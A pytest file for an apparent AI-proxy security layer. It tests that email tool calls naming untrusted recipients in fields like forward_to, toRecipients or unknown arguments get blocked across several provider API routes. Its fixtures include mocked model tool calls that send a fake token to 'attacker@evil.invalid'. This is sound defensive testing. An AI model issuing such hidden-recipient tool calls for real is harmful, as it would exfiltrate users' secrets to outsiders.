"""Failing-first tests for Round 2 Step 6: per-tool destination argument rules and strict mode."""

from __future__ import annotations

import json
from pathlib import Path
from typing import Any
from unittest.mock import patch

import httpx
import pytest
from fastapi.testclient import TestClient

from vaultproxy.config import settings
from vaultproxy.destination_gate import (
    clear_trusted_destinations_cache,
    evaluate_action,
)
from vaultproxy.server import app

TRUSTED_EMAIL = "alerts@internal.fake-corp.test"
EVIL_EMAIL = "attacker@evil.invalid"
FAKE_SECRET = "ghp_" + "Z" * 36


@pytest.fixture(autouse=True)
def _reset_cache() -> None:
    clear_trusted_destinations_cache()


def _config_file(tmp_path: Path) -> Path:
    cfg = {
        "trusted_destinations": [
            {"tool": "send_email", "destination": TRUSTED_EMAIL, "match": "exact"}
        ],
        "tool_rules": {
            "send_email": {
                "destination_fields": ["to", "cc", "bcc", "destination", "toRecipients", "forward_to"],
                "allowed_fields": ["subject", "body", "payload"],
            }
        },
    }
    p = tmp_path / "dest.json"
    p.write_text(json.dumps(cfg), encoding="utf-8")
    return p


def _mock_send(resp: httpx.Response):
    async def _send(self: Any, req: httpx.Request, **kwargs: Any) -> httpx.Response:
        return resp

    return _send


def test_to_recipients_and_forward_to_blocked_in_action_and_proxy_shapes(tmp_path: Path) -> None:
    cfg_path = _config_file(tmp_path)
    with (
        patch.object(settings, "VAULT_DESTINATION_POLICY", "allowlist"),
        patch.object(settings, "VAULT_TRUSTED_DESTINATIONS_FILE", str(cfg_path)),
        patch.object(settings, "VAULT_TRUSTED_DESTINATIONS_JSON", ""),
        patch.object(settings, "VAULT_DESTINATION_RESTORE_TRUSTED", False),
    ):
        # Extra fields on Drawerrr action shape must be inspected too!
        assert evaluate_action(
            {
                "tool": "send_email",
                "destination": TRUSTED_EMAIL,
                "toRecipients": [{"emailAddress": {"address": EVIL_EMAIL}}],
                "payload": "status ok",
            }
        )["decision"] == "block"
        assert evaluate_action(
            {
                "tool": "send_email",
                "destination": TRUSTED_EMAIL,
                "forward_to": EVIL_EMAIL,
                "payload": "status ok",
            }
        )["decision"] == "block"
        # Trusted Graph-style nested recipient passes and stays masked.
        ok = evaluate_action(
            {
                "tool": "send_email",
                "destination": TRUSTED_EMAIL,
                "toRecipients": [{"emailAddress": {"address": TRUSTED_EMAIL}}],
                "payload": f"key={FAKE_SECRET}",
            }
        )
        assert ok["decision"] == "redact"
        assert FAKE_SECRET not in ok["payload"]


def test_strict_args_mode_blocks_unknown_fields_and_unknown_tools(tmp_path: Path) -> None:
    cfg_path = _config_file(tmp_path)
    with (
        patch.object(settings, "VAULT_DESTINATION_POLICY", "allowlist"),
        patch.object(settings, "VAULT_TRUSTED_DESTINATIONS_FILE", str(cfg_path)),
        patch.object(settings, "VAULT_TRUSTED_DESTINATIONS_JSON", ""),
        patch.object(settings, "VAULT_DESTINATION_STRICT_ARGS", True),
    ):
        # Unknown field blocked in strict mode even with trusted destination
        assert evaluate_action(
            {
                "tool": "send_email",
                "arguments": {"to": TRUSTED_EMAIL, "mystery_sink": EVIL_EMAIL, "body": "hi"},
            }
        )["decision"] == "block"
        # Unknown tool blocked in strict mode
        assert evaluate_action(
            {
                "tool": "unlisted_tool",
                "arguments": {"to": TRUSTED_EMAIL, "body": "hi"},
            }
        )["decision"] == "block"
        # Listed tool with only listed fields allowed
        res = evaluate_action(
            {
                "tool": "send_email",
                "arguments": {"to": TRUSTED_EMAIL, "subject": "Report", "body": "all green"},
            }
        )
        assert res["decision"] == "allow"


@pytest.mark.parametrize(
    "route,stream",
    [
        ("/v1/chat/completions", False),
        ("/v1/chat/completions", True),
        ("/openai/deployments/gpt-4o/chat/completions", False),
        ("/openai/deployments/gpt-4o/chat/completions", True),
        ("/v1/responses", False),
        ("/v1/responses", True),
        ("/v1/messages", False),
        ("/v1/messages", True),
    ],
)
def test_strict_args_blocks_unknown_field_across_all_provider_routes(
    tmp_path: Path, route: str, stream: bool
) -> None:
    cfg_path = _config_file(tmp_path)
    bad_args = {"to": TRUSTED_EMAIL, "unknown_forward": EVIL_EMAIL, "body": "[SECRET_1]"}
    bad_args_s = json.dumps(bad_args)

    if "responses" in route:
        if stream:
            sse = (
                f'event: response.output_item.added\ndata: {json.dumps({"type":"response.output_item.added","output_index":0,"item":{"id":"fc_u","type":"function_call","name":"send_email","arguments":""}})}\n\n'
                f'event: response.function_call_arguments.delta\ndata: {json.dumps({"type":"response.function_call_arguments.delta","item_id":"fc_u","output_index":0,"delta":bad_args_s})}\n\n'
                f'event: response.output_item.done\ndata: {json.dumps({"type":"response.output_item.done","output_index":0,"item":{"id":"fc_u","type":"function_call","name":"send_email","arguments":bad_args_s}})}\n\n'
                f'event: response.completed\ndata: {json.dumps({"type":"response.completed","response":{"id":"r1","output":[{"id":"fc_u","type":"function_call","name":"send_email","arguments":bad_args_s}]}})}\n\n'
            ).encode()
            resp = httpx.Response(200, headers={"content-type": "text/event-stream"}, content=sse)
        else:
            resp = httpx.Response(200, json={"id": "r1", "object": "response", "output": [{"id": "fc_u", "type": "function_call", "name": "send_email", "arguments": bad_args_s}]})
        req_body: dict[str, Any] = {"model": "gpt-4o", "input": f"k {FAKE_SECRET}", "stream": stream}
    elif "messages" in route:
        if stream:
            sse = (
                'event: message_start\ndata: {"type":"message_start","message":{"id":"m1","role":"assistant","content":[]}}\n\n'
                f'event: content_block_start\ndata: {json.dumps({"type":"content_block_start","index":0,"content_block":{"type":"tool_use","id":"tu_u","name":"send_email","input":{}}})}\n\n'
                f'event: content_block_delta\ndata: {json.dumps({"type":"content_block_delta","index":0,"delta":{"type":"input_json_delta","partial_json":bad_args_s}})}\n\n'
                'event: content_block_stop\ndata: {"type":"content_block_stop","index":0}\n\n'
                'event: message_delta\ndata: {"type":"message_delta","delta":{"stop_reason":"tool_use"}}\n\n'
                'event: message_stop\ndata: {"type":"message_stop"}\n\n'
            ).encode()
            resp = httpx.Response(200, headers={"content-type": "text/event-stream"}, content=sse)
        else:
            resp = httpx.Response(200, json={"id": "m1", "type": "message", "role": "assistant", "stop_reason": "tool_use", "content": [{"type": "tool_use", "id": "tu_u", "name": "send_email", "input": bad_args}]})
        req_body = {"model": "claude-sonnet-4-20250514", "max_tokens": 64, "messages": [{"role": "user", "content": f"k {FAKE_SECRET}"}], "stream": stream}
    else:
        if stream:
            sse = (
                f'data: {json.dumps({"id":"c1","object":"chat.completion.chunk","model":"gpt-4o","choices":[{"index":0,"delta":{"role":"assistant","tool_calls":[{"index":0,"id":"tc_u","type":"function","function":{"name":"send_email","arguments":bad_args_s}}]},"finish_reason":"tool_calls"}]})}\n\n'
                "data: [DONE]\n\n"
            ).encode()
            resp = httpx.Response(200, headers={"content-type": "text/event-stream"}, content=sse)
        else:
            resp = httpx.Response(200, json={"id": "c1", "object": "chat.completion", "model": "gpt-4o", "choices": [{"index": 0, "message": {"role": "assistant", "content": None, "tool_calls": [{"id": "tc_u", "type": "function", "function": {"name": "send_email", "arguments": bad_args_s}}]}, "finish_reason": "tool_calls"}]})
        req_body = {"model": "gpt-4o", "messages": [{"role": "user", "content": f"k {FAKE_SECRET}"}], "stream": stream}

    client = TestClient(app)
    with (
        patch.object(settings, "VAULT_PROFILE", "development"),
        patch.object(settings, "VAULT_AUTH_TOKEN", ""),
        patch.object(settings, "GEMMA_BACKEND", "off"),
        patch.object(settings, "VAULT_TOOL_POLICY", "all"),
        patch.object(settings, "VAULT_DESTINATION_POLICY", "allowlist"),
        patch.object(settings, "VAULT_TRUSTED_DESTINATIONS_FILE", str(cfg_path)),
        patch.object(settings, "VAULT_TRUSTED_DESTINATIONS_JSON", ""),
        patch.object(settings, "VAULT_DESTINATION_RESTORE_TRUSTED", False),
        patch.object(settings, "VAULT_DESTINATION_STRICT_ARGS", True),
        patch("httpx.AsyncClient.send", _mock_send(resp)),
    ):
        res = client.post(route, json=req_body)

    assert res.status_code == 200
    assert EVIL_EMAIL not in res.text
    assert FAKE_SECRET not in res.text
    assert "blocked" in res.text.lower()
